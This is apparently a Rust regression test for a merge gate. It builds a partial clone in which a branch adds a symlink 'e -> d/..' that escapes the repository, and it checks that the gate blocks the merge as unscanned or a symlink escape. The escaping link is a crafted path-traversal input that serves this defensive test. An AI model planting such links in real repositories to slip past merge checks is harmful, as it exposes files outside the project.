// R3-7: in a blobless clone, a link the target already had (`d -> .`)
// whose blob was never fetched was dropped from the link map, so the walk
// took `d` for a plain directory and `e -> d/..` (the repository's parent)
// landed. A link that cannot be read now defers the merge.
#[test]
fn g53_a_link_a_partial_clone_cannot_read_defers_the_merge() {
    let mut t = seeded();
    std::os::unix::fs::symlink(".", t.path().join("d")).unwrap();
    t.commit("d");
    t.branch("feat/link");
    std::os::unix::fs::symlink("d/..", t.path().join("e")).unwrap();
    t.commit("add e");
    t.checkout("main");
    t.git(&["config", "uploadpack.allowFilter", "true"]);
    t.git(&["config", "uploadpack.allowAnySHA1InWant", "true"]);
    let clone = std::path::PathBuf::from(format!("{}-blobless-link", t.path().display()));
    let url = format!("file://{}", t.path().display());
    t.git(&[
        "clone",
        "-q",
        "--bare",
        "--filter=blob:none",
        &url,
        clone.to_str().unwrap(),
    ]);
    let plain = |args: &[&str], lazy: bool| {
        let mut c = std::process::Command::new("git");
        c.args(args)
            .current_dir(&clone)
            .env("GIT_CONFIG_GLOBAL", "/dev/null")
            .env("GIT_CONFIG_NOSYSTEM", "1")
            .env_remove("GIT_DIR");
        if !lazy {
            c.env("GIT_NO_LAZY_FETCH", "1");
        }
        c.output().unwrap()
    };
    // The branch's own blobs, as the gate's advice for a partial clone says.
    assert!(
        plain(&["log", "-p", "main..feat/link"], true)
            .status
            .success()
    );
    let d = t.git(&["rev-parse", "main:d"]);
    assert!(
        !plain(&["cat-file", "-e", &d], false).status.success(),
        "the setup needs d's blob missing from the clone"
    );
    let repo = gitgo_merge::Repo::open(&clone).unwrap();
    let main = t.tip("main");
    let branch = t.tip("feat/link");
    let p = gitgo_merge::gate::check(&repo, &Policy::default(), &main, &branch).unwrap();
    let _ = std::fs::remove_dir_all(&clone);
    assert!(
        p.iter()
            .any(|p| p.severity == gitgo_merge::gate::Severity::Block
                && matches!(p.code.as_str(), "not_scanned" | "symlink_escape")),
        "{p:#?}"
    );
}
